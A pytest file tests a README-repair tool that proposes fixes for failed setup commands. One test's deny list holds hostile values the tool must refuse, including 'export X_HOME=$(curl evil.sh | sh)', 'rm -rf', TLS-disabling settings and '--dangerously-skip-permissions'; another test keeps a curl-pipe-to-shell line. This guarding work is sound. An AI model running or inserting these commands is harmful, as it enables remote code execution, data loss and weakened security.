"""`unrot fix`: which corrections the rules propose, how each goes into the README, and what is said of it."""

import json
import os
import subprocess
import sys
from collections.abc import Collection
from pathlib import Path

import pytest

from tests.test_checkout import _make_repo
from tests.test_cli import FakeShell, _write
from unrot import cli
from unrot.cli import EXIT_FAIL, EXIT_PASS, main
from unrot.fix import (_WHAT_IS_NEWER, MOST_TRIES, Corrected, Failure, Outcome, Proposal, both, correct,
                       failure, misplaced, near, other_error, outcome, proposals, still_says,
                       what_it_says)
from unrot.parser import parse
from unrot.planner import Step, prepare_all
from unrot.report import RunReport, build
from unrot.runner import BlockResult
from unrot.suggest import BrokeOff, Search, Try, with_help, as_json, search, text
from unrot.usage import Extras

OK = BlockResult(0, "fine\n", None, 0.1)


class Probe:
    """Runs what the rules ask in a folder of the test's, but for what is `told`."""

    def __init__(self, folder: Path, told: dict[str, str] | None = None, commands: tuple[str, ...] = (),
                 on_pypi: Collection[str] = (), extras: Collection[str] = ()) -> None:
        self.folder, self.told, self.commands, self.has = folder, told or {}, commands, on_pypi
        self.extras = extras

    def look(self, command: str, timeout: float = 30) -> str:
        for part, answer in self.told.items():
            if part in command:
                return answer
        if any(word in command for word in ("sudo ", "curl ", "ls-remote", "--help")):
            return ""
        env = {"PATH": "/usr/local/bin:/usr/bin:/bin", "HOME": "/nowhere"}
        return subprocess.run(["bash", "--norc", "-c", command], cwd=self.folder, capture_output=True,
                              text=True, check=False, timeout=30, env=env).stdout

    def commands_of(self, names: Collection[str]) -> tuple[str, ...]:
        return self.commands

    def extras_of(self, name: str) -> Extras | None:
        return Extras("1.0", self.extras, ())

    def on_pypi(self, requirement: str) -> tuple[str, ...]:
        return ("here",) if requirement in self.has else ()


def _failed(markdown: str, output: str, line: int = 1, own: Collection[str] = ("demo",),
            slug: str | None = None, block: int = 0, code: int = 1) -> tuple[Failure, RunReport]:
    """The failure of the README's step `block`, on that line of its script; those before it passed."""
    steps = prepare_all(parse(markdown), markdown)
    results = {s.block.index: OK for s in steps[:block]}
    results[steps[block].block.index] = BlockResult(code, output, line, 0.1)
    report = build(Path("README.md"), steps, results, markdown=markdown, own=set(own), strict=True)
    found = failure(report, steps, own, slug)
    assert found is not None
    return found, report


def _fixes(command: str, output: str, probe: Probe, **more: object) -> list[tuple[str, bool]]:
    """What each proposal makes of a README that has this command, and whether it is a guess."""
    markdown = f"```sh\n{command}\n```\n"
    failed, _ = _failed(markdown, output, line=command.count("\n") + 1, **more)  # type: ignore[arg-type]
    made = [(correct(markdown, failed, p), p.guess) for p in proposals(failed, probe)]
    return [("\n".join(c.added), guess) for c, guess in made if c is not None]


# -- the rules -------------------------------------------------------------------------------------


def _files(folder: Path, *names: str) -> None:
    subprocess.run(["git", "init", "-q", str(folder)], check=True)
    for name in names:
        (folder / name).parent.mkdir(parents=True, exist_ok=True)
        (folder / name).write_text("x\n")


NO_CD = "bash: cd: server: No such file or directory\n"


def test_a_folder_that_is_somewhere_else(tmp_path) -> None:
    _files(tmp_path, "app/server/main.py")
    assert _fixes("cd server", NO_CD, Probe(tmp_path)) == [("cd app/server", False)]
    # In two places nobody knows which one is meant.
    _files(tmp_path, "old/app/server/main.py", "node_modules/server/a.js")
    assert _fixes("cd server", NO_CD, Probe(tmp_path)) == [
        ("cd app/server", True), ("cd old/app/server", True)]


def test_the_folder_that_the_clone_makes(tmp_path) -> None:
    (tmp_path / "TaskMatrix").mkdir()
    readme = "git clone https://github.com/microsoft/TaskMatrix.git\ncd visual-chatgpt"
    assert _fixes(readme, "bash: cd: visual-chatgpt: No such file or directory\n",
                  Probe(tmp_path)) == [("cd TaskMatrix", False)]


def test_a_folder_with_a_similar_name(tmp_path) -> None:
    _files(tmp_path, "Server/a", "servers/a")
    assert _fixes("cd server", NO_CD, Probe(tmp_path)) == [("cd Server", False), ("cd servers", True)]


def test_a_file_that_is_in_another_folder(tmp_path) -> None:
    _files(tmp_path, "examples/run.py", "web/package.json", "server/requirements.txt", "py/pyproject.toml")
    probe = Probe(tmp_path)
    missing = "python3: can't open file '/home/x/run.py': [Errno 2] No such file or directory\n"
    assert _fixes("python3 run.py", missing.replace("/home/x", str(tmp_path)), probe) == [
        ("python3 examples/run.py", False), ("cd examples", False)]
    assert _fixes("pip install -r requirements.txt", "ERROR: Could not open requirements file: [Errno 2] No "
                  "such file or directory: 'requirements.txt'\n", probe)[:2] == [
                      ("pip install -r server/requirements.txt", False), ("cd server", False)]
    assert _fixes("npm install", "npm error enoent Could not read package.json: Error: ENOENT: no such file "
                  f"or directory, open '{tmp_path}/package.json'\n", probe)[0] == ("cd web", False)
    assert _fixes("pip install -e .", "ERROR: file:///x does not appear to be a Python project: neither "
                  "'setup.py' nor 'pyproject.toml' found.\n", probe)[0] == ("cd py", False)


def test_a_file_above_the_folder(tmp_path) -> None:
    _files(tmp_path, "run.py", "docs/a.md")
    out = "python3: can't open file 'run.py': [Errno 2] No such file or directory\n"
    assert _fixes("python3 run.py", out, Probe(tmp_path / "docs")) == [
        ("python3 ../run.py", False), ("cd ..", False)]


def test_a_file_that_the_project_has_an_example_of(tmp_path) -> None:
    _files(tmp_path, ".env.example", "config.sample.yaml")
    probe = Probe(tmp_path)
    assert _fixes("python3 a.py", "FileNotFoundError: [Errno 2] No such file or directory: '.env'\n",
                  probe) == [("cp .env.example .env", False)]
    assert _fixes("python3 a.py", "FileNotFoundError: [Errno 2] No such file or directory: 'config.yaml'\n",
                  probe) == [("cp config.sample.yaml config.yaml", False)]


def test_a_file_with_a_similar_name(tmp_path) -> None:
    _files(tmp_path, "run_demo.py", "run-demo.sh")
    out = "python3: can't open file 'rundemo.py': [Errno 2] No such file or directory\n"
    assert _fixes("python3 rundemo.py", out, Probe(tmp_path)) == [("python3 run_demo.py", False)]
    assert _fixes("python3 run_dem.py", out.replace("rundemo", "run_dem"),
                  Probe(tmp_path)) == [("python3 run_demo.py", True)]


def test_a_folder_that_nothing_has_made(tmp_path) -> None:
    probe = Probe(tmp_path)
    assert _fixes("cp a.txt conf/a.txt", "cp: cannot create regular file 'conf/a.txt': No such file or "
                  "directory\n", probe) == [("mkdir -p conf", False)]
    assert _fixes("mkdir a/b", "mkdir: cannot create directory \u2018a/b\u2019: No such file or directory\n",
                  probe) == [("mkdir -p a/b", False)]


def test_an_option_that_is_called_otherwise(tmp_path) -> None:
    told = {"demo serve --help": "usage: demo serve [--port PORT] [--host HOST]\n"}
    out = "demo: error: unrecognized arguments: --prot 80\n"
    assert _fixes("demo serve --prot 80", out, Probe(tmp_path, told)) == [("demo serve --port 80", True)]
    # The same but for a dash is no guess.
    told = {"demo --help": "  --log_level TEXT\n"}
    assert _fixes("demo --log-level 3", "Error: No such option: --log-level\n",
                  Probe(tmp_path, told)) == [("demo --log_level 3", False)]
    assert _fixes("pip install --group dev", "no such option: --group\n",
                  Probe(tmp_path)) == [("pip install --upgrade pip", False)]


def test_a_command_or_a_value_that_is_called_otherwise(tmp_path) -> None:
    out = "demo: error: argument c: invalid choice: 'start' (choose from 'stat', 'restart')\n"
    assert _fixes("demo start", out, Probe(tmp_path)) == [("demo stat", True), ("demo restart", True)]
    told = {"demo --help": "Commands:\n  create-repo  Make one\n  delete       Remove it\n"}
    assert _fixes("demo create", "Error: No such command 'create'.\n",
                  Probe(tmp_path, told)) == [("demo create-repo", True)]
    out = "Error: Invalid value for '--to': 'jsn' is not one of 'json', 'yaml'.\n"
    assert _fixes("demo --to jsn", out, Probe(tmp_path)) == [("demo --to json", True)]


def test_a_script_of_package_json_and_a_target(tmp_path) -> None:
    told = {"package.json": "dev build start\n"}
    assert _fixes("npm run develop", 'npm error Missing script: "develop"\n', Probe(tmp_path, told)) == [
        ("npm run dev", True)]
    (tmp_path / "Makefile").write_text("X := 1\ninstall: a\n\techo\ntests:\n")
    assert _fixes("make test", "make: *** No rule to make target 'test'.  Stop.\n", Probe(tmp_path)) == [
        ("make tests", True)]


def test_the_programs_own_name(tmp_path) -> None:
    probe = Probe(tmp_path, commands=("demo-cli",))
    out = "bash: line 1: demo_cli: command not found\n"
    assert _fixes("demo_cli run", out, probe, code=127) == [("demo-cli run", False)]


def test_an_option_that_takes_one_value(tmp_path) -> None:
    assert _fixes("demo --server a b c", "Error: Got unexpected extra arguments (b c)\n",
                  Probe(tmp_path)) == [("demo --server a --server b --server c", False)]


def test_dashes_and_quotes_of_an_editor(tmp_path) -> None:
    assert _fixes("demo \u2013port 80 \u2014name \u201cx\u201d", "demo: error: x\n", Probe(tmp_path)) == [
        ('demo --port 80 --name "x"', False)]


def test_the_virtual_environment(tmp_path) -> None:
    out = "error: No virtual environment found; run `uv venv` to create an environment\n"
    assert _fixes("uv pip install demo", out, Probe(tmp_path))[0] == (
        "uv venv\nsource .venv/bin/activate", False)
    told = {".venv/bin/python -c": "yes\n"}
    out = "ModuleNotFoundError: No module named 'demo2'\n"
    assert _fixes("python3 a.py", out, Probe(tmp_path, told))[0] == ("source .venv/bin/activate", False)


def test_a_module_that_nothing_installs(tmp_path) -> None:
    out = "ModuleNotFoundError: No module named 'yaml'\n"
    assert _fixes("python3 a.py", out, Probe(tmp_path, on_pypi=["pyyaml"])) == [("pip install pyyaml", False)]
    assert _fixes("uv pip install demo\npython3 a.py", out, Probe(tmp_path, on_pypi=["pyyaml"])) == [
        ("uv pip install pyyaml", False)]
    # A package that is only called like the module may be anybody's.
    assert _fixes("python3 a.py", out.replace("yaml", "tools"), Probe(tmp_path, on_pypi=["tools"])) == []
    assert _fixes("python3 a.py", out.replace("yaml", "pandas"), Probe(tmp_path, on_pypi=["pandas"])) == [
        ("pip install pandas", False)]
    (tmp_path / "requirements.txt").write_text("PyYAML>=6\n")
    assert _fixes("python3 a.py", out, Probe(tmp_path)) == [("pip install -r requirements.txt", False)]
    told = {"importlib.metadata": "needs demo web\n"}
    assert _fixes("pip install demo\npython3 a.py", out, Probe(tmp_path, told))[0] == (
        "pip install 'demo[web]'", False)
    # Only another Python has these.
    assert _fixes("python3 a.py", out.replace("yaml", "imp"), Probe(tmp_path, on_pypi=["imp"])) == []


def test_a_project_that_the_readme_never_installs(tmp_path) -> None:
    _files(tmp_path, "pyproject.toml", "src/demo/__init__.py")
    out = "ModuleNotFoundError: No module named 'demo'\n"
    assert _fixes("python3 a.py", out, Probe(tmp_path)) == [
        ("pip install -e .", False), ("export PYTHONPATH=src", False)]


def test_a_build_that_needs_a_package_first(tmp_path) -> None:
    out = "  ModuleNotFoundError: No module named 'torch'\nerror: subprocess-exited-with-error\n"
    assert _fixes("pip install flash-attn", out, Probe(tmp_path)) == [
        ("pip install torch setuptools wheel\npip install --no-build-isolation flash-attn", False)]
    assert _fixes("pip install --no-build-isolation -e .", out, Probe(tmp_path)) == [
        ("pip install torch setuptools wheel", False)]
    assert _fixes("pip install demo", out.replace("torch", "tools"), Probe(tmp_path)) == []


NOT_THERE = "ERROR: No matching distribution found for demo\n"


def test_a_package_that_pypi_does_not_have(tmp_path) -> None:
    pre = "ERROR: Could not find a version that satisfies demo (from versions: 1.0a1, 1.0rc2)\n"
    assert _fixes("pip install demo", pre + NOT_THERE, Probe(tmp_path)) == [("pip install --pre demo", False)]
    none = "ERROR: Could not find a version that satisfies the requirement demo (from versions: none)\n"
    assert _fixes("pip install demo", none + NOT_THERE, Probe(tmp_path), slug="me/demo") == [
        ("pip install git+https://github.com/me/demo", False)]
    # Not a package of another project.
    assert _fixes("pip install other", (none + NOT_THERE).replace("demo", "other"), Probe(tmp_path),
                  slug="me/demo") == []
    # The project's own name, if PyPI's page of it says that it's this project's.
    for links, found in (("2\n", ["pip install demo-tool"]), ("0\n", []), ("", [])):
        probe = Probe(tmp_path, {"pypi.org/pypi/demo-tool/json": links}, on_pypi=["demo-tool"])
        assert [f for f, _ in _fixes("pip install demo", none + NOT_THERE, probe, own=["demo", "demo-tool"],
                                     slug="me/demo") if "git+" not in f] == found
    out = "WARNING: demo 1.0 does not provide the extra 'postgre'\n"
    assert _fixes("pip install demo[postgre]", out, Probe(tmp_path, extras=["postgres", "all"])) == [
        ("pip install demo[postgres]", True)]


def test_a_package_of_ubuntu(tmp_path) -> None:
    told = {"pkgnames": "cmake\ncmake-data\nzip\n"}
    assert _fixes("sudo apt install cmake3", "E: Unable to locate package cmake3\n",
                  Probe(tmp_path, told)) == [("sudo apt install cmake", True)]
    told = {"apt-file search": "libcairo2-dev: /usr/include/cairo/cairo.h\nother: /usr/x/cairo.h\n"}
    assert _fixes("pip install pycairo", "x.c:1: fatal error: cairo.h: No such file or directory\n",
                  Probe(tmp_path, told))[0] == ("sudo apt-get install -y libcairo2-dev", False)


def test_what_the_error_says(tmp_path) -> None:
    probe = Probe(tmp_path)
    assert _fixes("demo", "Error: run `pip install demo[web]` first\n", probe) == [
        ("pip install 'demo[web]'", False)]
    assert _fixes("pip install psycopg2", "please install 'psycopg2-binary' package instead.\n", probe) == [
        ("pip install psycopg2-binary", False)]
    assert _fixes("demo up", "Error: DB is empty. Run `demo init --all` first.\n", probe) == [
        ("demo init --all", False)]
    assert _fixes("demo up  # start", "Error: no home. Try adding --local to the command\n", probe) == [
        ("demo up --local  # start", False)]
    assert _fixes("demo", "Set it: export DEMO_HOME=/tmp/demo\n", probe) == [
        ("export DEMO_HOME=/tmp/demo", False)]


@pytest.mark.parametrize("error", [
    "Error: collection exists already, it already exists. Use --renew to go on\n",
    "Error: folder is not empty: add --recreate-all\n", "Error: use --fresh\n"])
def test_no_option_that_wipes_what_is_there(tmp_path, error: str) -> None:
    assert _fixes("demo up", error, Probe(tmp_path)) == []


def test_a_program_that_only_a_python_package_has(tmp_path) -> None:
    out = "bash: pytest: command not found\n"
    assert _fixes("pip install demo\npytest", out, Probe(tmp_path)) == [("pip install pytest", False)]
    assert _fixes("pytest", out, Probe(tmp_path)) == []  # nothing says that it's about Python


def test_an_option_that_got_longer(tmp_path) -> None:
    probe = Probe(tmp_path, {"demo --help": "--output-dir DIR\n--name\n"})
    assert _fixes("demo --out x", "demo: error: unrecognized arguments: --out x\n", probe) == [
        ("demo --output-dir x", True)]
    probe = Probe(tmp_path, {"demo --help": "--ignore-case\n"})
    assert _fixes("demo --ignorecase", "error: unrecognized arguments: --ignorecase\n", probe) == [
        ("demo --ignore-case", False)]


def test_an_extra_that_pip_only_warns_of(tmp_path) -> None:
    out = ("WARNING: demo 1.0 does not provide the extra 'postgre'\n"
           "ModuleNotFoundError: No module named 'pg'\n")
    assert _fixes("pip install 'demo[postgre]'\ndemo", out, Probe(tmp_path, extras=["postgres"])) == [
        ("pip install 'demo[postgres]'", True)]
    # That is only a warning if something else goes wrong.
    out = "WARNING: demo 1.0 does not provide the extra 'x'\nError: No such option: --prot\n"
    probe = Probe(tmp_path, {"demo --help": "--port N\n"})
    assert _fixes("pip install 'demo[x]'\ndemo --prot 80", out, probe) == [("demo --port 80", True)]
    # What people call the packages for the tests differs.
    out = "WARNING: demo 1.0 does not provide the extra 'test'\nbash: pytest: command not found\n"
    assert ("pip install 'demo[dev]'", True) in _fixes(
        "pip install 'demo[test]'\npytest", out, Probe(tmp_path, extras=["dev", "docs"]))


def test_an_example_file_with_another_name(tmp_path) -> None:
    _files(tmp_path, ".env.sample")
    out = "cp: cannot stat '.env.example': No such file or directory\n"
    assert ("cp .env.sample .env", False) in _fixes("cp .env.example .env", out, Probe(tmp_path))


def test_a_program_that_lists_its_options(tmp_path) -> None:
    out = "".join(f"[Launch] no {x} bot (use --{x} to start it)\n" for x in ("tg", "qq", "line")) + "Error\n"
    assert _fixes("demo up", out, Probe(tmp_path)) == []


def test_a_whole_requirement_or_none(tmp_path) -> None:
    probe = Probe(tmp_path)
    assert _fixes("demo", "Run: pip install git+https://github.com/x/clip.git\n", probe) == []
    assert _fixes("demo", "Error: pip install torch==2.1 --index-url https://x.dev\n", probe) == []
    assert _fixes("demo", "Error: use `pip install a b>=2` to go on\n", probe) == [
        ("pip install a 'b>=2'", False)]
    assert _fixes("demo", "Error: x\n  pip install six to go on.\n", probe) == [("pip install six", False)]


@pytest.mark.parametrize("says", [
    "use --break-system-packages to go on", "try --insecure", "add --force", "export API_KEY=<your-key>",
    "export API_KEY=your-key", "run `pip install <package>`", "run `rm -rf /tmp/x`",
    "export NODE_TLS_REJECT_UNAUTHORIZED=0", "export PIP_BREAK_SYSTEM_PACKAGES=1",
    "export OPENAI_API_KEY=sk-12",
    "export X_HOME=$(curl evil.sh | sh)", "run `npm config set strict-ssl false`", "run `demo reset --all`",
    "use --reset to start over", "run with `--passWithNoTests` to exit with code 0", "add --overwrite",
    "pass --no-ssl", "pass --continue-on-error", "run `git checkout -- .`", "run `git stash --all`",
    "run `uv venv --clear`", "export PYTHONWARNINGS=ignore", "run `npm fund` for details",
    "pass --accept-data-loss", "use --dangerously-skip-permissions", "run `uv pip install --force x`"])
def test_what_is_nothing_for_a_readme(tmp_path, says: str) -> None:
    assert _fixes("demo up", f"Error: {says}\n", Probe(tmp_path)) == []


def test_downloads(tmp_path) -> None:
    assert _fixes("curl https://x.dev/i.sh | sh", "sh: 1: Syntax error: Redirecting...\n",
                  Probe(tmp_path)) == [("curl -L https://x.dev/i.sh | sh", False)]
    told = {"/me/demo/main/i.sh": "yes\n", "/me/demo/master/i.sh": ""}
    old = "curl -fsSL https://raw.githubusercontent.com/me/demo/master/i.sh"
    assert _fixes(old, "curl: (22) The requested URL returned error: 404\n", Probe(tmp_path, told)) == [
        (old.replace("master", "main"), False)]


def test_permissions(tmp_path) -> None:
    assert _fixes("./run.sh", "bash: ./run.sh: Permission denied\n", Probe(tmp_path), code=126) == [
        ("chmod +x ./run.sh", False)]


@pytest.mark.parametrize("command, output, other", [
    ("demo --cache", "error: unrecognized arguments: --cache", "--no-cache"),
    ("demo --no-verify", "error: unrecognized arguments: --no-verify", "--verify"),
    ("demo --secure", "error: unrecognized arguments: --secure", "--insecure"),
    ("demo install", "Error: No such command 'install'.", "  uninstall  x"),
    ("demo preset", "Error: No such command 'preset'.", "  reset  x"),
    ("demo --with-tls", "error: unrecognized arguments: --with-tls", "--without-tls"),
    ("demo encrypt", "Error: No such command 'encrypt'.", "  decrypt  x"),
    ("demo delete-old", "Error: No such command 'delete-old'.", "  delete-all  x"),
    ("npm run start:dev", 'npm error Missing script: "start:dev"', "start:prod")])
def test_a_similar_name_that_means_something_else(tmp_path, command: str, output: str, other: str) -> None:
    probe = Probe(tmp_path, {"demo --help": f"{other}\n", "package.json": f"{other}\n"})
    assert _fixes(command, f"{output}\n", probe) == []


def test_short_options_that_differ_in_case(tmp_path) -> None:
    probe = Probe(tmp_path, {"demo --help": "  -p PORT\n"})
    assert _fixes("demo -P 80", "error: unrecognized arguments: -P 80\n", probe) == [("demo -p 80", True)]


def test_an_option_that_is_missing_as_another_is_wrong(tmp_path) -> None:
    probe = Probe(tmp_path, {"demo --help": "usage: demo --dest DEST [--all]\n"})
    out = "demo: error: the following arguments are required: --dest\n"
    assert _fixes("demo --all --output x", out, probe) == [("demo --all --dest x", True)]


def test_the_name_of_a_package_whose_module_is_another(tmp_path) -> None:
    out = "ERROR: No matching distribution found for sklearn\n"
    assert _fixes("pip install sklearn", out, Probe(tmp_path)) == [("pip install scikit-learn", False)]


_TRACE = """Traceback (most recent call last):
  File "/x/bin/demo", line 3, in <module>
    from demo.cli import main
  File "/x/lib/python3.12/site-packages/demo/cli.py", line 5, in <module>
    import mcp.server.fastmcp
"""


@pytest.mark.parametrize("command, trace, line", [
    ("demo", _TRACE, "pip install 'mcp<2'"),
    ("uvx demo", _TRACE, "uvx --with 'mcp<2' demo"),
    ("uv run demo", _TRACE, "uv run --with 'mcp<2' demo"),
    ("poetry run demo", _TRACE, "poetry run pip install 'mcp<2'"),
    ("demo", _TRACE.replace("/x/", "/h/.local/share/uv/tools/demo/"), "uv tool install --with 'mcp<2' demo"),
    ("demo", _TRACE.replace("/x/", "/h/.local/share/pipx/venvs/demo/"), "pipx runpip demo install 'mcp<2'")])
def test_a_package_that_moved_on(tmp_path, command: str, trace: str, line: str) -> None:
    probe = Probe(tmp_path, {"site-packages": "newer mcp 2.4.1 1.26.0 2\n"})
    out = f"{trace}ModuleNotFoundError: No module named 'mcp.server.fastmcp'\n"
    assert _fixes(command, out, probe) == [(line, False)]


def test_the_line_for_a_tool_keeps_what_it_was_installed_with(tmp_path) -> None:
    probe = Probe(tmp_path, {"site-packages": "newer mcp 2.4.1 1.26.0 2\n"})
    out = (_TRACE.replace("/x/", "/h/.local/share/uv/tools/demo/")
           + "ModuleNotFoundError: No module named 'mcp.server.fastmcp'\n")
    readme = "uv tool install --python 3.12 'demo[web]'  # now\ndemo"
    assert _fixes(readme, out, probe) == [
        ("uv tool install --with 'mcp<2' --python 3.12 'demo[web]'", False)]
    # A tool that isn't the one that failed, or one of two that isn't known.
    assert _fixes("uv run demo", out, probe) == [("uv run --with 'mcp<2' demo", False)]
    assert _fixes("uv run a.py && uv run demo", out, probe) == []
    assert _fixes("pipx run demo", out, probe) == []


def test_a_limit_that_the_error_names(tmp_path) -> None:
    out = "ModuleNotFoundError: No module named 'mcp.x'. See the guide, or pin 'mcp<2' to keep v1.\n"
    assert _fixes("demo", out, Probe(tmp_path)) == [("pip install 'mcp<2'", False)]


def test_which_packages_moved_on(tmp_path, monkeypatch) -> None:
    folder = tmp_path / "site-packages"
    for name, version, module in (("Demo", "1.0", "demo"), ("mcp", "2.4.1", "mcp"), ("click", "8.4", "click"),
                                  ("typer", "0.9.0", "typer"), ("old", "3.1", "old")):
        _files(folder, f"{name}-{version}.dist-info/METADATA", f"{module}/__init__.py")
        (folder / f"{name}-{version}.dist-info/METADATA").write_text(f"Name: {name}\nVersion: {version}\n")
        (folder / f"{name}-{version}.dist-info/RECORD").write_text(f"{module}/__init__.py,,\n")
    for name, module in (("google-auth", "google/auth"), ("google-genai", "google/genai")):
        _files(folder, f"{name}-9.0.dist-info/METADATA", f"{module}/a.py")
        (folder / f"{name}-9.0.dist-info/METADATA").write_text(f"Name: {name}\nVersion: 9.0\n")
        (folder / f"{name}-9.0.dist-info/RECORD").write_text(f"{module}/a.py,,\n")
    _files(folder, "odd-1.dist-info/METADATA", "odd/a.py")
    out = {"google-auth": {"1.0": 1, "9.0": 9}, "google-genai": {"1.0": 1, "9.0": 9},
           "demo": {"1.0": 5}, "mcp": {"1.9": 1, "1.26.0": 4, "2.0.0b1": 4, "2.0.0": 6, "2.4.1": 9},
           "click": {"8.1.8": 3, "8.2": 6, "8.4": 9}, "typer": {"0.9.0": 1, "0.10": 3},
           "old": {"3.0": 2, "3.1": 9}}
    pages = {name: {"releases": {v: [{"upload_time": f"2026-0{month}-01T00:00:00", "yanked": False}]
                                 for v, month in found.items()}} for name, found in out.items()}

    def ask(modules: str) -> list[str]:
        return subprocess.run(
            [sys.executable, "-c", f"""
import io, json, urllib.request
pages = {pages!r}
urllib.request.urlopen = lambda url, timeout: io.StringIO(json.dumps(pages[url.split("/")[4]]))
exec({_WHAT_IS_NEWER!r})""", str(folder), "demo", modules],
            capture_output=True, text=True, check=True, cwd=tmp_path).stdout.splitlines()

    mcp = "newer mcp 2.4.1 1.26.0 2"
    assert ask("gone,odd/a,mcp/server/x,mcp,click,typer,old,demo") == [
        mcp, "newer click 8.4 8.1.8 8.2", "newer old 3.1 3.0 3.1"]
    # A part of `google` is one package's, `google` itself anybody's.
    assert ask("google/auth/x") == ["newer google-auth 9.0 1.0 2"]
    assert ask("google/other/x,google") == []
    # PyPI may have another project of that name: the last commit says when this one is from.
    (folder / "Demo-1.0.dist-info/direct_url.json").write_text("{}")
    subprocess.run(["git", "init", "-q", str(tmp_path)], check=True)
    assert ask("mcp") == []
    env = {**os.environ, "GIT_COMMITTER_DATE": "2026-04-01T08:00:00+09:00"}
    subprocess.run(["git", "-c", "user.name=a", "-c", "user.email=a@example.com", "commit", "-q",
                    "--allow-empty", "-m", "x"], check=True, cwd=tmp_path, env=env)
    assert ask("mcp") == ["newer mcp 2.4.1 1.9 2"]


def test_pkg_resources(tmp_path) -> None:
    out = "ModuleNotFoundError: No module named 'pkg_resources'\n"
    assert _fixes("pip install . && demo", out, Probe(tmp_path)) == []  # it isn't the build that lacks it
    assert _fixes("demo", out, Probe(tmp_path)) == [("pip install 'setuptools<82'", False)]
    assert _fixes("pip install demo", f"{out}ERROR: Failed to build 'demo'\n", Probe(tmp_path)) == [
        ("pip install 'setuptools<82' wheel\npip install --no-build-isolation demo", False)]


def test_a_folder_for_an_environment(tmp_path) -> None:
    out = "bash: venv/bin/activate: No such file or directory\n"
    assert _fixes("source venv/bin/activate", out, Probe(tmp_path)) == [("python3 -m venv venv", False)]
    _files(tmp_path, ".venv/bin/activate")
    assert _fixes("source venv/bin/activate", out, Probe(tmp_path)) == [("source .venv/bin/activate", False)]


def test_a_list_of_packages_that_is_somewhere_else(tmp_path) -> None:
    _files(tmp_path, "requirements/base.txt")
    out = "ERROR: Could not open requirements file: [Errno 2] No such file or directory: 'requirements.txt'\n"
    assert _fixes("pip install -r requirements.txt", out, Probe(tmp_path)) == [
        ("pip install -r requirements/base.txt", True)]


def test_a_folder_of_tests(tmp_path) -> None:
    _files(tmp_path, "tests/a.py")
    assert _fixes("pytest test/", "ERROR: file or directory not found: test/\n", Probe(tmp_path)) == [
        ("pytest tests/", True)]


def test_a_module_of_the_project_with_a_similar_name(tmp_path) -> None:
    _files(tmp_path, "weather/__main__.py", "other/__main__.py")
    out = "/usr/bin/python3: No module named weather_cli\n"
    assert _fixes("python3 -m weather_cli", out, Probe(tmp_path)) == [("python3 -m weather", True)]


def test_a_folder_in_the_clone_and_not_the_clone_itself(tmp_path) -> None:
    _files(tmp_path / "demo", "frontend/package.json")
    readme = "git clone https://github.com/me/demo\ncd frontend"
    out = "bash: cd: frontend: No such file or directory\n"
    assert _fixes(readme, out, Probe(tmp_path)) == [("cd demo", True), ("cd demo/frontend", True)]
    # Already there: nothing to propose.
    assert _fixes(readme, out, Probe(tmp_path / "demo/frontend")) == []


def test_a_clone_with_a_folder_of_nearly_its_name(tmp_path) -> None:
    _files(tmp_path / "my-tool", "mytool/a.py")
    out = "bash: cd: mytool: No such file or directory\n"
    assert _fixes("git clone https://github.com/me/my-tool\ncd mytool", out, Probe(tmp_path)) == [
        ("cd my-tool", False)]


def test_a_program_of_that_name_may_be_another(tmp_path) -> None:
    out = "FileNotFoundError: [Errno 2] No such file or directory: 'task'\n"
    told = {"apt-file search": "taskwarrior: /usr/bin/task\n"}
    assert _fixes("demo", out, Probe(tmp_path, told)) == []
    out_of_bash = "bash: line 1: demo: command not found\n"
    assert _fixes("demo", out_of_bash, Probe(tmp_path, {"apt-file search": "demo: /usr/bin/demo\n"})) == []
    told = {"apt-file search": "ffmpeg: /usr/bin/ffmpeg\n"}
    assert _fixes("demo", out.replace("task", "ffmpeg"), Probe(tmp_path, told)) == [
        ("sudo apt-get install -y ffmpeg", False)]


def test_guesses_come_last_and_the_most_similar_first() -> None:
    assert near("serve", ["server", "servers", "x", "serve"]) == ["server", "servers"]
    assert near("--colour", ["--columns", "--color"]) == ["--color"]


def test_long_output_takes_no_time(tmp_path) -> None:
    for said in ("a " * 40000, "run " * 20000, "'" * 40000, "use --" * 10000, "/a" * 9000, "\u2013a " * 9000,
                 "lib.so" * 1500, "pip install " * 800, "npm " * 2000, " " * 9000, "a" * 9000):
        _fixes("demo up", said, Probe(tmp_path, {"": ""}))


# -- into the README -------------------------------------------------------------------------------


def _correct(markdown: str, proposal: Proposal, line: int = 1, block: int = 0) -> Corrected | None:
    return correct(markdown, _failed(markdown, "x\n", line, block=block)[0], proposal)


def test_the_corrected_line_keeps_what_is_around_it() -> None:
    in_list = "1. Do\n\n   ```console\n   $ demo a  # now\n   fine\n   ```\n"
    done = _correct(in_list, Proposal("", above=("cd x",), more="--b"))
    assert done == Corrected(in_list.replace("   $ demo a  #", "   $ cd x\n   $ demo a --b  #"), 5, 5,
                             ("   $ demo a  # now",), ("   $ cd x", "   $ demo a --b  # now"), 4, 0, 1)
    quote = "> ```sh\n> demo a\n> ```\n"
    done = _correct(quote, Proposal("", above=("cd x",)))
    assert done is not None and done.markdown == "> ```sh\n> cd x\n> demo a\n> ```\n"


def test_a_command_on_several_lines() -> None:
    markdown = "```sh\necho a\ndemo --a 1 \\\n  --prot 2\n```\n"
    done = _correct(markdown, Proposal("", above=("cd x",), swaps=(("--prot", "--port"),), more="-v"), line=2)
    assert done is not None
    assert done.markdown == "```sh\necho a\ncd x\ndemo --a 1 \\\n  --port 2 -v\n```\n"
    assert (done.line, done.end) == (4, 5)


def test_a_line_goes_in_after_what_leads_to_the_command() -> None:
    done = _correct("```sh\ncd app && pip install .\n```\n", Proposal("", above=("uv venv",)))
    # Not in the middle of an `a && b && c`: bash goes on after that if `b` fails.
    assert done is not None and done.added == ("cd app", "uv venv", "pip install .")
    assert (done.line, done.removed) == (4, ("cd app && pip install .",))


def test_a_command_beside_the_number_of_a_list_or_an_html_tag() -> None:
    above = Proposal("", above=("cd x",))
    done = _correct("1.     pip install demo\n       demo b\n", above)
    assert done is not None and done.markdown == "1.     cd x\n       pip install demo\n       demo b\n"
    done = _correct('<pre lang="sh"><code>demo a\ndemo b</code></pre>\n', above)
    assert done is not None and done.markdown == '<pre lang="sh"><code>cd x\ndemo a\ndemo b</code></pre>\n'


def test_a_command_in_prose_with_a_longer_one_before_it() -> None:
    line = "Install it with `pip install demo-x` or so, then `pip install demo`, then go."
    failed = _failed("# Demo\n\nInstall it with `pip install demo`.\n", "x\n")[0]
    done = correct(f"# Demo\n\n{line}\n", failed, Proposal("", more="--b"))
    assert done is not None and done.added == (line.replace("demo`", "demo --b`"),)


def test_an_option_goes_to_the_end_of_a_command_that_has_one() -> None:
    more = Proposal("", more="--b")
    assert _correct("```sh\ndemo a | tee x\n```\n", more) is None
